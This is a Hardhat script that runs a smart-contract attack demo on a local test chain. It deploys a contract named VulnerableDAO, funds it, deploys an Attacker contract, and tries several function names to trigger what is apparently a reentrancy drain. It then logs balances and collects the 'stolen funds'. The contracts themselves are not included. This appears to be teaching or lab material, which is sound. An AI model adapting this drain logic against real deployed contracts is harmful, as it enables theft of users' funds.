// scripts/deploy.js (CommonJS, robust attacker-calling logic)
const hre = require("hardhat");

async function main() {
  const { ethers } = hre;
  const [deployer, attackerEOA] = await ethers.getSigners();

  console.log("Deployer EOA:", deployer.address);
  console.log("Attacker EOA:", attackerEOA.address);

  // 1) Deploy VulnerableDAO
  const DAO = await ethers.getContractFactory("VulnerableDAO", deployer);
  const dao = await DAO.deploy();
  await dao.deployed();
  console.log("DAO deployed at:", dao.address);

  // 2) Fund the DAO via its payable deposit() function
  if (typeof dao.deposit === "function") {
    const fundTx = await dao
      .connect(deployer)
      .deposit({ value: ethers.utils.parseEther("10") });
    await fundTx.wait();
    console.log(
      "DAO funded with 10 ETH. Balance:",
      ethers.utils.formatEther(await ethers.provider.getBalance(dao.address))
    );
  } else {
    console.error(
      "ERROR: DAO has no deposit() payable function. Check contract."
    );
    process.exit(1);
  }

  // 3) Deploy Attacker contract from attacker EOA
  const Attacker = await ethers.getContractFactory("Attacker", attackerEOA);
  const attackerContract = await Attacker.deploy(dao.address);
  await attackerContract.deployed();
  console.log("Attacker deployed at:", attackerContract.address);

  // Balances before attack
  console.log(
    "Before attack - DAO balance:",
    ethers.utils.formatEther(await ethers.provider.getBalance(dao.address))
  );
  console.log(
    "Before attack - Attacker contract balance:",
    ethers.utils.formatEther(
      await ethers.provider.getBalance(attackerContract.address)
    )
  );

  // --- Robust attack logic start ---
  console.log(
    "Attacker ABI functions:",
    Object.keys(attackerContract.interface.functions)
  );

  const hasFn = (sig) =>
    Object.prototype.hasOwnProperty.call(
      attackerContract.interface.functions,
      sig
    );

  try {
    if (hasFn("depositAndAttack()")) {
      console.log("Calling depositAndAttack() with 1 ETH...");
      const tx = await attackerContract
        .connect(attackerEOA)
        .depositAndAttack({
          value: ethers.utils.parseEther("1"),
          gasLimit: 3_000_000,
        });
      await tx.wait();
    } else if (hasFn("depositToDAO()") && hasFn("attack()")) {
      console.log("Using depositToDAO() then attack() flow...");
      // fund attacker contract from attacker EOA
      const fund = await attackerEOA.sendTransaction({
        to: attackerContract.address,
        value: ethers.utils.parseEther("1"),
      });
      await fund.wait();
      // call depositToDAO (should forward funds to DAO)
      const dep = await attackerContract
        .connect(attackerEOA)
        .depositToDAO({ gasLimit: 300_000 });
      await dep.wait();
      const atk = await attackerContract
        .connect(attackerEOA)
        .attack({ gasLimit: 3_000_000 });
      await atk.wait();
    } else if (hasFn("attack()")) {
      console.log(
        "Found attack(). Trying with value, then without if needed..."
      );
      // try payable first
      try {
        const tx = await attackerContract
          .connect(attackerEOA)
          .attack({ value: ethers.utils.parseEther("1"), gasLimit: 3_000_000 });
        await tx.wait();
      } catch (e) {
        console.log("attack() with value failed — trying without value...");
        const tx2 = await attackerContract
          .connect(attackerEOA)
          .attack({ gasLimit: 3_000_000 });
        await tx2.wait();
      }
    } else if (hasFn("deposit()") && hasFn("attack()")) {
      // attacker contract might expect deposit()+attack()
      console.log(
        "Attacker has deposit()+attack() — funding contract then calling deposit+attack..."
      );
      const fund = await attackerEOA.sendTransaction({
        to: attackerContract.address,
        value: ethers.utils.parseEther("1"),
      });
      await fund.wait();
      const dep = await attackerContract
        .connect(attackerEOA)
        .deposit({ gasLimit: 300_000 });
      await dep.wait();
      const atk = await attackerContract
        .connect(attackerEOA)
        .attack({ gasLimit: 3_000_000 });
      await atk.wait();
    } else {
      // fallback: try common alternative names after funding attacker contract
      console.log(
        "Unknown attacker ABI. Funding attacker contract (1 ETH) and trying fallback names..."
      );
      await attackerEOA.sendTransaction({
        to: attackerContract.address,
        value: ethers.utils.parseEther("1"),
      });

      if (hasFn("exploit()")) {
        await attackerContract
          .connect(attackerEOA)
          .exploit({ gasLimit: 3_000_000 });
      } else if (hasFn("run()")) {
        await attackerContract
          .connect(attackerEOA)
          .run({ gasLimit: 3_000_000 });
      } else {
        throw new Error(
          "Attacker contract does not expose a recognized attack function. Check Attacker.sol and ABI above."
        );
      }
    }

    console.log("Attack transaction mined.");
  } catch (err) {
    console.error("Attack step failed:", err);
    throw err;
  }
  // --- Robust attack logic end ---

  // Mine a block to ensure state is updated
  await hre.network.provider.send("evm_mine");

  // Balances after attack
  console.log(
    "After attack - DAO balance:",
    ethers.utils.formatEther(await ethers.provider.getBalance(dao.address))
  );
  console.log(
    "After attack - Attacker contract balance:",
    ethers.utils.formatEther(
      await ethers.provider.getBalance(attackerContract.address)
    )
  );

  // 5) Collect stolen funds to attacker EOA (if collect exists)
  try {
    if (hasFn("collect()")) {
      const collectTx = await attackerContract.connect(attackerEOA).collect();
      await collectTx.wait();
      console.log(
        "Collected to attacker EOA. Attacker EOA balance (approx):",
        ethers.utils.formatEther(
          await ethers.provider.getBalance(attackerEOA.address)
        )
      );
    } else {
      console.log("No collect() on attacker contract (skipping).");
    }
  } catch (e) {
    console.log("Collect failed (optional):", e.message);
  }
}

main().catch((error) => {
  console.error("Script error:", error);
  process.exitCode = 1;
});
